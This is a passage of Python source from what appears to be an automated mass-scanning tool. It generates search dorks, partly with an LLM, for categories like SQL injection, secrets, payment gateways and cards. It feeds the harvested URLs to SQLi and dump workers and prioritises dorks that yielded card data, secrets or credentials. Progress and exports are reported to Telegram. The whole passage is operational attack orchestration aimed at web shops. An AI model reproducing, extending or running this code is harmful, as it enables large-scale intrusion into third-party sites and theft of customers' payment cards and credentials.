                self._hits_since_export += 1
                if self._hits_since_export >= self._auto_export_threshold:
                    self._hits_since_export = 0
                    try:
                        filepath = await self._write_export()
                        if filepath:
                            await self._send_export_file(filepath)
                    except Exception as e:
                        self._track_error("export", f"{type(e).__name__}: {str(e)[:120]}", url)
        except asyncio.TimeoutError:
            self._track_error("timeout", f"URL processing timed out ({_timeout}s)", url)
            try:
                domain = urlparse(url).netloc
                self.db.record_url_failure(url, domain, f"timeout_{_timeout}s")
                # v10g: Put domain on 30-min cooldown so it doesn't eat semaphore
                # slots again this cycle. Cleared automatically on next cycle start.
                import time as _time_cd
                self._domain_timeout_cooldown[domain] = _time_cd.monotonic() + 1800
                logger.debug(f"[DomainCooldown] {domain} → 30-min cooldown after timeout")
            except Exception as e:
                logger.debug(f"recording URL timeout failure: {e}")
        except asyncio.CancelledError:
            raise  # Don't swallow cancellation
        except ConnectionError as e:
            self._track_error("network", f"Connection: {type(e).__name__}: {str(e)[:80]}", url)
            try:
                domain = urlparse(url).netloc
                self.db.record_url_failure(url, domain, f"conn_{type(e).__name__}")
            except Exception as _exc:
                logger.debug(f"Suppressed Exception: {_exc}")
                pass
        except DorkerException as de:
            cat = categorize_exception(de)
            self._track_error(cat, f"{type(de).__name__}: {str(de)[:150]}", url)
            try:
                domain = urlparse(url).netloc
                tag = f"{cat}_{type(de).__name__}"[:200]
                self.db.record_url_failure(url, domain, tag)
            except Exception as _exc:
                logger.debug(f"Suppressed Exception: {_exc}")
        except Exception as e:
            de = wrap_exception(e, url=url, stage="consumer_worker")
            cat = categorize_exception(de)
            self._track_error(cat, f"{type(e).__name__}: {str(e)[:150]}", url)
            try:
                domain = urlparse(url).netloc
                self.db.record_url_failure(url, domain, f"{cat}_{type(e).__name__}"[:200])
            except Exception as _exc:
                logger.debug(f"Suppressed Exception: {_exc}")

    # ──────────────────────────────────────────────────────────
    # v7.0 Step 9: Producer-Consumer URL Pipeline
    # Decouples dork search (producer) from URL processing (consumers)
    # so searching never blocks on slow SQLi/dump operations.
    # ──────────────────────────────────────────────────────────

    _URL_QUEUE_SENTINEL = None  # Signals consumers to stop

    async def _url_consumer_worker(
        self,
        worker_id: int,
        url_queue: asyncio.Queue,
        results_list: list,
        findings_list: list,
        counter: list,
        dork_url_map: dict,
    ):
        """Persistent consumer worker — pulls URLs from queue, processes them.

        Runs until it receives a sentinel (None) from the queue.
        Results are appended to the shared lists for cycle accumulation.
        """
        while True:
            item = await url_queue.get()
            if item is self._URL_QUEUE_SENTINEL:
                url_queue.task_done()
                break
            url = item
            self.seen_urls.add(url)
            try:
                await self._process_url_safe(url, results_list, findings_list)
                counter.append(1)
            except Exception as e:
                logger.debug(f"[Consumer-{worker_id}] Error processing {url[:60]}: {e}")
            finally:
                url_queue.task_done()

    async def _build_master_dork_pool(self):
        """v7.9: Build the master dork pool once — persists across cycles.

        Generates base dorks, applies mutations/scoring/AI enrichment,
        and stores the result in self._master_dork_pool.  Called once at
        start() and periodically refreshed every `pool_refresh_cycles` cycles.
        Returns the pool size.
        """
        logger.info("[DorkPool] Building master dork pool...")

        # 1. Generate base dorks (wrapped — must not crash pipeline)
        try:
            dorks = await asyncio.to_thread(
                lambda: self.generator.generate_all(
                    max_total=self.config.max_dorks,
                    max_per_pattern=self.config.max_per_pattern,
                    priority_ratio=getattr(self.config, 'priority_dork_ratio', 0.0),
                    dork_mode=getattr(self.config, 'dork_mode', 'both'),
                    dork_scorer=getattr(self.searcher, 'dork_scorer', None),
                )
            )
        except Exception as e:
            logger.error(f"[DorkPool] generate_all() failed: {e}")
            dorks = getattr(self, '_master_dork_pool', None) or []
            if not dorks:
                logger.error("[DorkPool] No fallback dorks — pool will be empty!")
        base_count = len(dorks)

        # 2. Sort by effectiveness score
        if hasattr(self.searcher, "dork_scorer") and self.searcher.dork_scorer:
            dorks = self.searcher.dork_scorer.sort_dorks(dorks)
            logger.info(f"[DorkPool] Sorted {len(dorks)} dorks by effectiveness score")
        elif self.config.dork_shuffle:
            _seed = hash(frozenset(dorks)) & 0xFFFFFFFF
            random.Random(_seed).shuffle(dorks)

        # 3. Inject top-performing dorks from DB
        try:
            top_db_dorks = self.db.get_top_dorks(limit=30)
            if top_db_dorks:
                top_dork_strings = [d[0] for d in top_db_dorks if d[1] > 5.0]
                if top_dork_strings:
                    existing_set = set(dorks)
                    new_top = [d for d in top_dork_strings if d not in existing_set]
                    if new_top:
                        dorks = new_top + dorks
                        logger.info(f"[DorkPool] Injected {len(new_top)} top-scoring dorks from DB")
        except Exception as e:
            logger.debug(f"[DorkPool] Top dork injection error: {e}")

        # 4. Dork mutation (regional, CVE, mutated)
        if self.dork_mutator and getattr(self.config, 'dork_mutation_enabled', True):
            try:
                seed_dorks = dorks[:100]
                mutated = self.dork_mutator.mutate_batch(seed_dorks, variants_per_dork=2)
                regional = self.dork_mutator.generate_regional_dorks(seed_dorks[:30], max_count=500)
                cve_dorks = self.dork_mutator.generate_cve_dorks(max_count=300)
                new_dorks = set(dorks)
                new_dorks.update(mutated)
                new_dorks.update(regional)
                new_dorks.update(cve_dorks)
                dorks = list(new_dorks)
                _mseed = hash(frozenset(dorks)) & 0xFFFFFFFF
                random.Random(_mseed).shuffle(dorks)
                logger.info(f"[DorkPool] Mutations: {base_count} → {len(dorks)} dorks "
                           f"(+{len(mutated)} mutated, +{len(regional)} regional, "
                           f"+{len(cve_dorks)} CVE)")
            except Exception as e:
                logger.debug(f"[DorkPool] Mutation failed: {e}")

        # 5. AI-powered dork generation
        if self.ai_dorker and getattr(self.config, 'ai_dorks_enabled', True):
            try:
                categories = ["sqli", "secrets", "gateways", "admin", "cards", "checkout", "ecommerce", "store_finder", "store_inject"]
                ai_new_dorks: List[str] = []
                # v10k: serial loop — Ollama is single-threaded so parallel gather
                # causes later categories to time out while waiting in queue.
                # 1.5b model generates ~15 tok/s × 300 max_tokens ≈ 20-35s per cat;
                # 75s timeout gives 2× headroom without blocking indefinitely.
                for cat in categories:
                    try:
                        cat_dorks = await asyncio.wait_for(
                            self.ai_dorker.generate(category=cat, count=8),
                            timeout=75.0,  # was 40s — too tight for 7b; 1.5b@300tok≈35s
                        )
                        ai_new_dorks.extend(cat_dorks)
                    except asyncio.TimeoutError:
                        logger.warning(f"[DorkPool] AI {cat} timed out (>75s) — skipping category")
                    except Exception as ai_err:
                        logger.warning(f"[DorkPool] AI {cat} generation failed: {ai_err}")
                if ai_new_dorks:
                    existing_set = set(dorks)
                    unique_ai = [d for d in ai_new_dorks if d not in existing_set]
                    # v9.6: LLM batch scoring of AI-generated dorks
                    try:
                        unique_ai = await asyncio.wait_for(
                            llm_score_dork_batch(unique_ai),
                            timeout=60.0,
                        )
                    except Exception as _score_err:
                        logger.debug(f"[DorkPool] LLM dork scoring skipped: {_score_err}")
                    dorks.extend(unique_ai)
                    _aseed = hash(frozenset(dorks)) & 0xFFFFFFFF
                    random.Random(_aseed).shuffle(dorks)
                    logger.info(f"[DorkPool] AI generated {len(unique_ai)} unique dorks")
            except Exception as e:
                logger.debug(f"[DorkPool] AI dork generation failed: {e}")

        self._master_dork_pool = dorks
        self._pool_built_at_cycle = self.cycle_count
        # Reset offset to 0 only if this is first build (not a refresh)
        if not hasattr(self, '_dork_offset') or self._dork_offset is None:
            _saved_cp = self.db.get_dork_checkpoint()
            self._dork_offset = _saved_cp.get("dork_offset", 0) if _saved_cp else 0
            if self._dork_offset > 0:
                logger.info(f"[DorkPool] Restored offset: {self._dork_offset}/{len(dorks)}")
        logger.info(f"[DorkPool] Master pool ready: {len(dorks)} dorks (base={base_count})")
        return len(dorks)

    async def run_dork_cycle(self, dorks: List[str] = None, category: str = None):
        """Run one cycle of dorking + processing with concurrent URL scanning.

        v7.9: Uses the master dork pool built at startup.  Only regenerates
        the pool every `pool_refresh_cycles` cycles to pick up fresh patterns
        and scoring updates.  The offset advances through the stable pool.

        Args:
            dorks: Optional specific dorks to use (otherwise uses master pool)
            category: Optional category for targeted generation
        """
        self.cycle_count += 1
        self.skip_cycle = False
        self._reset_cycle_errors()
        cycle_start_time = asyncio.get_event_loop().time()
        logger.info(f"=== CYCLE {self.cycle_count} STARTING ===")
        # v10g: Clear per-domain timeout cooldowns at cycle start so domains
        # that timed out last cycle get a fresh shot next cycle.
        self._domain_timeout_cooldown = {}

        # v10k: Reset stale engine block states from the previous cycle.
        # Engines whose cooldown has already expired kept their BLOCKED/COOLDOWN
        # status indefinitely — causing 9 engines to appear blocked on cycle start.
        if hasattr(self.searcher, 'health'):
            self.searcher.health.reset_for_new_cycle()

        # Periodic cleanup: remove processed URL entries older than dedup_ttl_days
        _dedup_ttl = getattr(self.config, 'dedup_ttl_days', 3)
        _cleanup_every = getattr(self.config, 'dedup_cleanup_every_n_cycles', 1)
        if self.cycle_count % max(_cleanup_every, 1) == 1:
            try:
                self.db.cleanup_old_processed_urls(max_age_days=_dedup_ttl)
                logger.debug(f"Cleaned up processed URLs older than {_dedup_ttl} days")
            except DatabaseError as e:
                logger.warning(f"DB error cleaning up old processed URLs: {e}")
            except Exception as e:
                logger.debug(f"cleaning up old processed URLs: {e}")
            try:
                self.db.purge_old_scan_history(max_age_days=14)
                logger.debug("Purged old scan history entries")
            except DatabaseError as e:
                logger.warning(f"DB error purging old scan history: {e}")
            except Exception as e:
                logger.debug(f"purging old scan history: {e}")
            try:
                _sd_max = getattr(self.config, 'seen_domains_max_age_hours', 72)
                if _sd_max > 0:
                    self.db.prune_seen_domains(_sd_max)
                    self.seen_domains = self.db.get_seen_domains()
            except DatabaseError as e:
                logger.warning(f"DB error pruning seen_domains: {e}")
            except Exception as e:
                logger.debug(f"pruning seen_domains: {e}")
            try:
                _fu_max = getattr(self.config, 'failed_urls_max_age_hours', 48)
                if _fu_max > 0:
                    self.db.prune_failed_urls(_fu_max)
            except DatabaseError as e:
                logger.warning(f"DB error pruning failed_urls: {e}")
            except Exception as e:
                logger.debug(f"pruning failed_urls: {e}")

        # --- v7.9: Use master dork pool (stable across cycles) ---
        # Refresh pool periodically to incorporate new scoring/patterns
        _pool_refresh_every = getattr(self.config, 'pool_refresh_cycles', 10)
        _needs_refresh = (
            not hasattr(self, '_master_dork_pool')
            or self._master_dork_pool is None
            or (_pool_refresh_every > 0 and self.cycle_count % _pool_refresh_every == 0)
        )

        if dorks is not None:
            # Explicit dorks passed (e.g. from /target command) — use as-is
            pass
        elif category:
            dorks = await asyncio.to_thread(
                lambda: self.generator.generate_targeted(category, max_count=500)
            )
        else:
            if _needs_refresh:
                await self._build_master_dork_pool()
                logger.info(f"[DorkPool] Pool refreshed at cycle {self.cycle_count} "
                           f"({len(self._master_dork_pool)} dorks)")
            dorks = self._master_dork_pool

        # CRITICAL FIX #2: Validate all dorks before using them
        original_count = len(dorks)
        dorks = [d for d in dorks if validate_dork(d)]
        if len(dorks) < original_count:
            logger.warning(f"Filtered out {original_count - len(dorks)} invalid dorks "
                          f"({len(dorks)} valid remaining)")

        # Per-cycle lightweight injections: top-scorers and card-replay dorks
        # These go at the FRONT of cycle_dorks (below) — not modifying master pool
        _cycle_priority_dorks: List[str] = []
        try:
            top_db_dorks = self.db.get_top_dorks(limit=30)
            if top_db_dorks:
                top_strs = [d[0] for d in top_db_dorks if d[1] > 5.0]
                existing = set(dorks)
                new_top = [d for d in top_strs if d not in existing]
                if new_top:
                    _cycle_priority_dorks.extend(new_top)
                    logger.info(f"Injected {len(new_top)} top-scoring dorks for this cycle")
        except Exception as e:
            logger.debug(f"Top dork injection error: {e}")

        try:
            card_dorks = self.db.get_card_yielding_dorks(limit=20)
            if card_dorks:
                existing = set(dorks)
                card_new = [d for d in card_dorks if d not in existing]
                card_replay = [d for d in card_dorks if d in existing]
                _cycle_priority_dorks.extend(card_new + card_replay)
                if card_new or card_replay:
                    logger.info(
                        f"Card replay: {len(card_new)} new + "
                        f"{len(card_replay)} replayed card-yielding dorks"
                    )
        except Exception as e:
            logger.debug(f"Card dork replay error: {e}")

        # --- Per-cycle dork batching: slice from master pool + prepend priority ---
        _dorks_per_cycle = getattr(self.config, "dorks_per_cycle", 500)
        if _dorks_per_cycle > 0 and len(dorks) > _dorks_per_cycle:
            # v7.9: Rotate through the STABLE master pool
            start_idx = self._dork_offset % len(dorks)
            end_idx = start_idx + _dorks_per_cycle
            if end_idx <= len(dorks):
                cycle_dorks = dorks[start_idx:end_idx]
            else:
                # Wrap around
                cycle_dorks = dorks[start_idx:] + dorks[: end_idx - len(dorks)]
            self._dork_offset = end_idx % len(dorks)
            logger.info(
                f"Dork batch: {start_idx}→{end_idx} of {len(dorks)} "
                f"({_dorks_per_cycle} this cycle, offset advancing)"
            )
        else:
            cycle_dorks = dorks

        # Prepend per-cycle priority dorks (top-scorers + card replay)
        if _cycle_priority_dorks:
            cycle_dorks = _cycle_priority_dorks + cycle_dorks
            logger.info(f"Prepended {len(_cycle_priority_dorks)} priority dorks to cycle")

        # Compute dork list fingerprint for checkpoint validation
        dork_hash = hashlib.md5("|".join(cycle_dorks[:20]).encode()).hexdigest()[:12]

        # Check for resume checkpoint from previous crash/reboot
        resume_index = 0
        checkpoint = self.db.get_dork_checkpoint()
        if checkpoint and checkpoint.get("dork_hash") == dork_hash:
            resume_index = checkpoint.get("dork_index", 0)
            if resume_index > 0 and resume_index < len(cycle_dorks):
                logger.info(
                    f"Resuming from dork {resume_index}/{len(cycle_dorks)} (checkpoint)"
                )
                await self._send_progress(
                    f"⏩ <b>Resuming</b> from dork {resume_index}/{len(cycle_dorks)} (saved checkpoint)"
                )
            else:
                resume_index = 0

        # Per-cycle limits
        _cycle_max_time = getattr(self.config, "cycle_max_time", 3600)
        _cycle_max_urls = getattr(self.config, "cycle_max_urls", 300)

        logger.info(
            f"Processing {len(cycle_dorks)} dorks this cycle "
            f"(time limit: {_cycle_max_time}s, URL cap: {_cycle_max_urls or 'unlimited'})"
        )
        await self._send_progress(
            f"🔄 <b>Cycle {self.cycle_count}</b> — {len(cycle_dorks)}/{len(dorks)} dorks\n"
            f"\n"
            f"⏱ Time limit:  {_cycle_max_time}s\n"
            f"🔗 URL cap:     {_cycle_max_urls or '∞'}\n"
            f"⚡ Workers:     {self.config.concurrent_url_limit}"
        )

        cycle_urls_found = 0
        _consecutive_zero_batches = 0  # v10f: track batches returning 0 URLs for global backoff
        cycle_urls_processed = 0  # Track URLs actually processed for cap
        cycle_findings = []  # Use list for thread-safe counting
        cycle_results = []
        cycle_cookies = 0

        # --- v7.0 Step 9: Producer-Consumer Pipeline ---
        # Start persistent consumer workers that pull URLs from a shared queue.
        # The dork search loop (producer) feeds URLs into the queue.
        # Consumers process URLs concurrently — search never blocks on slow dump operations.
        _num_consumers = min(self.config.concurrent_url_limit, 80)  # v10j: hard cap 500 → 80 — OOM fix
        _url_queue = asyncio.Queue(maxsize=_num_consumers * 4)  # backpressure
        _consumer_counter = []  # track how many URLs consumers processed
        _dork_url_map_cycle = {}  # shared across batches for outcome scoring

        consumer_tasks = []
        for cid in range(_num_consumers):
            t = asyncio.create_task(
                self._url_consumer_worker(
                    cid, _url_queue, cycle_results, cycle_findings,
                    _consumer_counter, _dork_url_map_cycle,
                )
            )
            consumer_tasks.append(t)

        logger.info(f"[ProdCon] Started {_num_consumers} consumer workers, queue capacity {_url_queue.maxsize}")

        # v7.9: Store on self so start()'s except handler can clean up on crash
        self._active_consumer_tasks = consumer_tasks
        self._active_url_queue = _url_queue
        self._active_num_consumers = _num_consumers

        _prev_results_len = 0  # Track cycle_results index for per-batch dork scoring

        # v7.9: Wrap search loop in try/finally to always shut down consumers
        # --- Parallel dork search: batch N dork searches concurrently ---
        _dork_batch_size = getattr(self.config, 'dork_batch_size', 5)

        for batch_start in range(0, len(cycle_dorks), _dork_batch_size):
            if not self.running:
                logger.info("Pipeline stopped, breaking cycle")
                break
            if self.skip_cycle:
                logger.info(
                    f"Cycle skipped at dork {batch_start}/{len(cycle_dorks)} — moving to next cycle"
                )
                break

            batch_end = min(batch_start + _dork_batch_size, len(cycle_dorks))
            dork_batch = cycle_dorks[batch_start:batch_end]

            # --- Pre-batch checks (time/URL cap) ---
            elapsed = asyncio.get_event_loop().time() - cycle_start_time
            if _cycle_max_time > 0 and elapsed >= _cycle_max_time:
                logger.info(
                    f"Cycle time limit reached ({_cycle_max_time}s) at dork "
                    f"{batch_start}/{len(cycle_dorks)} — advancing to next cycle"
                )
                await self._send_progress(
                    f"⏱ <b>Time limit</b> ({_cycle_max_time}s) reached at dork "
                    f"{batch_start}/{len(cycle_dorks)} — moving to next cycle"
                )
                break

            if _cycle_max_urls > 0 and cycle_urls_processed >= _cycle_max_urls:
                logger.info(
                    f"Cycle URL cap reached ({_cycle_max_urls}) at dork "
                    f"{batch_start}/{len(cycle_dorks)} — advancing to next cycle"
                )
                await self._send_progress(
                    f"🔗 <b>URL cap</b> ({_cycle_max_urls}) reached at dork "
                    f"{batch_start}/{len(cycle_dorks)} — moving to next cycle"
                )
                break

            # Skip dorks before checkpoint resume point
            effective_batch = []
            for bi, dork in enumerate(dork_batch):
                global_idx = batch_start + bi
                if global_idx < resume_index:
                    continue
                effective_batch.append((global_idx, dork))

            if not effective_batch:
                continue

            # Checkpoint + stats for first dork in batch
            first_idx = effective_batch[0][0]
            self.reporter.stats.dorks_processed += len(effective_batch)
            if first_idx % 10 == 0:
                try:
                    self.db.save_dork_checkpoint(
                        self.cycle_count, first_idx, dork_hash,
                        dork_offset=getattr(self, '_dork_offset', 0),
                    )
                except Exception as e:
                    logger.debug(f"saving dork checkpoint: {e}")

            # Progress update every 50 dorks
            if (first_idx + 1) % 50 == 0 or (batch_start == 0):
                _elapsed_min = (asyncio.get_event_loop().time() - cycle_start_time) / 60
                await self._send_progress(
                    f"⏳ Dork <b>{first_idx + 1}/{len(cycle_dorks)}</b>\n"
                    f"🌐 URLs scanned: {cycle_urls_processed}/{_cycle_max_urls or '∞'}\n"
                    f"🎯 Findings: {len(cycle_findings)}\n"
                    f"⏱ Elapsed: {_elapsed_min:.0f}m"
                )
                await asyncio.sleep(0)

            if first_idx + 1 == 50 and cycle_urls_found == 0:
                await self._send_progress(
                    "⚠️ First 50 dorks returned 0 URLs. "
                    "Search engines may be rate-limiting or proxies may be dead."
                )

            # === PARALLEL DORK SEARCH ===
            # Search all dorks in this batch concurrently
            # v7.0: 15 engines per dork (was 5) — 3× wider search coverage
            _parallel_engines = getattr(self.config, 'parallel_engine_count', 15)
            _randomize_page = getattr(self.config, 'search_page_randomize', True)

            async def _search_one_dork(dork_text):
                try:
                    # v7.1: Check dork result cache first (avoid re-fetching from search engines)
                    _dk_hash = hashlib.md5(dork_text.encode()).hexdigest()
                    _cached = self.db.get_cached_dork_urls(_dk_hash, "all", max_age_hours=48)
                    if _cached:
                        logger.debug(f"Dork cache hit: {len(_cached)} URLs for {dork_text[:40]}")
                        return _cached
                    
                    results = await self.searcher.search(
                        dork_text, self.config.results_per_dork,
                        parallel_engines=_parallel_engines,
                        randomize_page=_randomize_page,
                    )
                    
                    # v7.1: Cache the results
                    if results:
                        try:
                            self.db.cache_dork_urls(_dk_hash, "all", results[:200])
                        except Exception:
                            pass  # Cache is best-effort
                    
                    return results
                except Exception as e:
                    logger.debug(f"Search error for dork: {e}")
                    return []

            search_tasks = [_search_one_dork(d) for _, d in effective_batch]
            search_results = await asyncio.gather(*search_tasks, return_exceptions=True)

            # Collect all URLs from the batch, deduplicate/filter
            all_batch_urls = []
            _dork_url_map = {}  # v5.0: Track which dork produced which URLs for outcome scoring
            for (global_idx, dork), raw_urls in zip(effective_batch, search_results):
                if isinstance(raw_urls, Exception):
                    self._track_error("search", str(raw_urls)[:200])
                    continue

                urls = raw_urls or []

                # Decode HTML entities in URLs (search engines return &amp; instead of &)
                urls = [html_module.unescape(u) for u in urls]

                # v3.6.6: Normalize URLs to deduplicate tracking-param variants
                _seen_normalized = set()
                _deduped_urls = []
                for u in urls:
                    norm = normalize_url(u)
                    if norm not in _seen_normalized:
                        _seen_normalized.add(norm)
                        _deduped_urls.append(u)
                urls = _deduped_urls

                # Update dork scorer
                if hasattr(self.searcher, "dork_scorer") and self.searcher.dork_scorer:
                    self.searcher.dork_scorer.record(dork, len(urls))
                
                # v5.0: Update DB dork score with URL count
                try:
                    self.db.update_dork_score(dork, len(urls))
                except Exception as _exc:
                    logger.debug(f"Suppressed Exception: {_exc}")
                    pass

                if not urls:
                    continue

                # Filter URLs
                _revisit_hours = getattr(self.config, "domain_revisit_hours", 24)
                _url_dedup = getattr(self.config, "url_dedup_enabled", True)
                _max_retries = getattr(self.config, "max_url_retries", 3)
                _smart_cooldown = getattr(self.config, "smart_domain_cooldown", True)
                _cd_clean = getattr(self.config, "domain_cooldown_clean_hours", 1.0)
                _cd_error = getattr(self.config, "domain_cooldown_error_hours", 6.0)
                _cd_finding = getattr(self.config, "domain_cooldown_finding_hours", 0.0)
                _skip_reasons = {"dedup": 0, "cooldown": 0, "blacklist": 0, "max_retries": 0, "non_store": 0, "endpoint_dup": 0}

                filtered_urls = []
                for url in urls:
                    if self._should_skip_url(url):
                        _skip_reasons["blacklist"] += 1
                        continue
                    domain = urlparse(url).netloc
                    # v7.0 C.4: Endpoint fingerprint dedup — cheap in-memory check first
                    _ep_fp = _endpoint_fingerprint(url)
                    if _ep_fp in self._endpoint_fps:
                        _skip_reasons["endpoint_dup"] += 1
                        continue
                    # v3.6.6: Use normalized URL for dedup check (DB I/O)
                    _norm_url = normalize_url(url)
                    if _url_dedup and self.db.is_url_processed(_norm_url):
                        _skip_reasons["dedup"] += 1
                        continue
                    # v6.2: Smart domain cooldown — scale by scan result
                    _use_flat_cd = True
                    if _smart_cooldown and hasattr(self.db, 'get_smart_domain_cooldown'):
                        try:
                            _cd_hours = self.db.get_smart_domain_cooldown(
                                domain, clean_hours=_cd_clean,
                                error_hours=_cd_error, finding_hours=_cd_finding,
                            )
                            if _cd_hours > 0 and self.db.is_domain_on_cooldown(domain, _cd_hours):
                                _skip_reasons["cooldown"] += 1
                                continue
                            _use_flat_cd = False
                        except Exception:
                            pass  # Fall through to flat cooldown
                    if _use_flat_cd and self.db.is_domain_on_cooldown(domain, _revisit_hours):
                        _skip_reasons["cooldown"] += 1
                        continue
                    if (
                        hasattr(self.db, "get_url_fail_count")
                        and self.db.get_url_fail_count(url) >= _max_retries
                    ):
                        _skip_reasons["max_retries"] += 1
                        continue
                    # Store-relevance filter (cards_only mode)
                    if getattr(self.config, 'cards_only_reporting', False):
                        if not self._is_store_relevant(url):
                            _skip_reasons["non_store"] += 1
                            continue
                    filtered_urls.append(url)
                    # v7.0 C.4: register fingerprint
                    if len(self._endpoint_fps) < self._ENDPOINT_FP_MAX:
                        self._endpoint_fps.add(_ep_fp)

                skipped_total = sum(_skip_reasons.values())
                if skipped_total > 0:
                    reasons = ", ".join(f"{k}={v}" for k, v in _skip_reasons.items() if v > 0)
                    logger.info(f"Filtered {skipped_total}/{len(urls)} URLs — {reasons}")

                # v9.4: Negative dork scoring — penalize dorks that return mostly blacklisted/useless URLs
                if len(urls) >= 3:  # Only score dorks with enough data
                    _blacklist_rate = (_skip_reasons["blacklist"] + _skip_reasons["non_store"]) / len(urls)
                    if _blacklist_rate > 0.80:
                        # 80%+ of results are garbage — penalize this dork heavily
                        try:
                            self.db.update_dork_score(dork, 0, vulns=-2, cards=0, secrets=0, creds=0)
                            if hasattr(self.searcher, "dork_scorer") and self.searcher.dork_scorer:
                                self.searcher.dork_scorer.record_outcome(dork, vulns=-2, cards=0, secrets=0, creds=0)
                            logger.debug(f"Dork penalized (blacklist_rate={_blacklist_rate:.0%}): {dork[:60]}")
                        except Exception:
                            pass  # Don't crash on scoring errors

                if filtered_urls:
                    logger.info(
                        f"[{global_idx + 1}/{len(cycle_dorks)}] Dork: {dork[:60]}... → {len(filtered_urls)} new URLs"
                    )
                    all_batch_urls.extend(filtered_urls)
                    # v5.0: Track dork→URL mapping for outcome scoring
                    for fu in filtered_urls:
                        _dork_url_map[fu] = dork

            if not all_batch_urls:
                # v10f: Global backoff when engines are all rate-limited
                _consecutive_zero_batches += 1
                if _consecutive_zero_batches >= 5:
                    _backoff = min(30 * (_consecutive_zero_batches - 4), 120)
                    logger.warning(f"[Search] {_consecutive_zero_batches} consecutive empty batches — backing off {_backoff}s")
                    await asyncio.sleep(_backoff)
                else:
                    await asyncio.sleep(2.0)  # v10f: was 0.2s, too aggressive when rate-limited
                continue

            # v10h: Removed redundant pre-sort — final sort happens after
            # Wayback/LLM/priority-queue augment the list (see v7.2 sort below)

            # v9.6: LLM re-ranking of ambiguous URLs
            try:
                all_batch_urls = await self._llm_rescore_urls(all_batch_urls)
            except Exception as _llm_err:
                logger.debug(f"[LLM] URL rescore skipped: {_llm_err}")

            # v6.2: Wayback mining — supplement URLs with historical endpoints (expanded)
            # v10h: Share a single aiohttp session across all Wayback domains
            _wb_limit = getattr(self.config, 'wayback_urls_per_batch', 50)
            if self.wayback_miner:
                try:
                    import aiohttp
                    domains_in_batch = set()
                    for u in all_batch_urls[:30]:
                        from urllib.parse import urlparse as _wp
                        _d = _wp(u).hostname
                        if _d:
                            domains_in_batch.add(_d)
                    _wb_added = 0
                    async with aiohttp.ClientSession(
                        timeout=aiohttp.ClientTimeout(total=30),
                        headers={"User-Agent": self.config.user_agent if hasattr(self.config, 'user_agent') else "Mozilla/5.0"},
                    ) as _wb_session:
                      for domain in list(domains_in_batch)[:8]:
                        if _wb_added >= _wb_limit:
                            break
                        # v10h.3: Skip hardened/blocklisted domains — no point mining Wayback for them
                        _bare_wb = domain.split(":")[0].lower()
                        if self.config.should_skip_domain(_bare_wb):
                            logger.debug(f"[WAYBACK] Skipping blocklisted domain: {_bare_wb}")
                            continue
                        if hasattr(self, '_waf_banned_domains') and _bare_wb in self._waf_banned_domains:
                            logger.debug(f"[WAYBACK] Skipping WAF-banned domain: {_bare_wb}")
                            continue
                        wb_result = await self.wayback_miner.mine(domain, _wb_session)
                        if wb_result and wb_result.param_urls:
                            new_urls = [wu for wu in wb_result.param_urls[:50]
                                       if wu not in self.seen_urls and wu not in all_batch_urls]
                            if new_urls:
                                _take = min(len(new_urls), _wb_limit - _wb_added)
                                all_batch_urls.extend(new_urls[:_take])
                                _wb_added += _take
                                logger.info(f"[WAYBACK] Added {_take} historical param URLs from {domain}")
                        elif wb_result and wb_result.urls:
                            new_urls = [wu for wu in wb_result.urls[:50]
                                       if wu not in self.seen_urls and wu not in all_batch_urls]
                            if new_urls:
                                _take = min(len(new_urls), _wb_limit - _wb_added)
                                all_batch_urls.extend(new_urls[:_take])
                                _wb_added += _take
                                logger.info(f"[WAYBACK] Added {_take} historical URLs from {domain}")
                    # v9.11: Report wayback mining summary to Telegram
                    if _wb_added > 0:
                        try:
                            await self._send_progress(
                                f"📜 <b>Wayback Mining:</b> +{_wb_added} historical URLs supplemented"
                            )
                        except Exception:
                            pass
                except Exception as e:
                    logger.debug(f"Wayback mining error: {e}")

            # ═══ v11: Sitemap.xml mining — extract parameterized URLs from sitemaps ═══
            # Sitemaps often contain EVERY parameterized page on the site, including
            # ones not linked from the homepage. Prime source of injectable URLs.
            try:
                import aiohttp as _sm_aiohttp
                _sm_domains_seen: set = getattr(self, '_sitemap_mined_domains', set())
                if not hasattr(self, '_sitemap_mined_domains'):
                    self._sitemap_mined_domains = _sm_domains_seen
                
                _sm_candidates = set()
                for u in all_batch_urls[:30]:
                    from urllib.parse import urlparse as _smp
                    _d = _smp(u).hostname
                    if _d and _d not in _sm_domains_seen:
                        _sm_candidates.add(_d)
                
                _sm_added = 0
                _sm_limit = 40  # Max URLs to add from sitemaps per batch
                if _sm_candidates:
                    async with _sm_aiohttp.ClientSession(
                        timeout=_sm_aiohttp.ClientTimeout(total=15),
                        headers={"User-Agent": self.config.user_agent if hasattr(self.config, 'user_agent') else "Mozilla/5.0"},
                    ) as _sm_session:
                        for _sm_domain in list(_sm_candidates)[:5]:
                            if _sm_added >= _sm_limit:
                                break
                            _sm_domains_seen.add(_sm_domain)
                            
                            # Skip blocked domains
                            _bare_sm = _sm_domain.split(":")[0].lower()
                            if self.config.should_skip_domain(_bare_sm):
                                continue
                            
                            # Try sitemap.xml and sitemap_index.xml
                            _sitemap_urls_raw: list = []
                            for _sm_path in ('/sitemap.xml', '/sitemap_index.xml', '/sitemap.txt'):
                                _sm_url = f"https://{_sm_domain}{_sm_path}"
                                try:
                                    async with _sm_session.get(_sm_url, ssl=False, allow_redirects=True) as _sm_resp:
                                        if _sm_resp.status != 200:
                                            continue
                                        _sm_text = await _sm_resp.text(errors="ignore")
                                        if not _sm_text:
                                            continue
                                        
                                        # Extract URLs from XML <loc> tags or plain text lines
                                        import re as _sm_re
                                        _locs = _sm_re.findall(r'<loc>\s*(https?://[^<]+)\s*</loc>', _sm_text, _sm_re.I)
                                        if not _locs and _sm_path.endswith('.txt'):
                                            _locs = [l.strip() for l in _sm_text.splitlines() if l.strip().startswith('http')]
                                        
                                        # Check for sitemap index (contains nested sitemaps)
                                        if '<sitemapindex' in _sm_text.lower() and _locs:
                                            # Fetch first 3 child sitemaps
                                            for _child_sm in _locs[:3]:
                                                try:
                                                    async with _sm_session.get(_child_sm, ssl=False) as _child_resp:
                                                        if _child_resp.status == 200:
                                                            _child_text = await _child_resp.text(errors="ignore")
                                                            _child_locs = _sm_re.findall(r'<loc>\s*(https?://[^<]+)\s*</loc>', _child_text, _sm_re.I)
                                                            _sitemap_urls_raw.extend(_child_locs)
                                                except Exception:
                                                    continue
                                        else:
                                            _sitemap_urls_raw.extend(_locs)
                                        
                                        if _sitemap_urls_raw:
                                            break  # Got URLs, no need to try other sitemap paths
                                except Exception:
                                    continue
                            
                            # Filter to parameterized URLs only (have ? or numeric path segments)
                            for _sm_u in _sitemap_urls_raw:
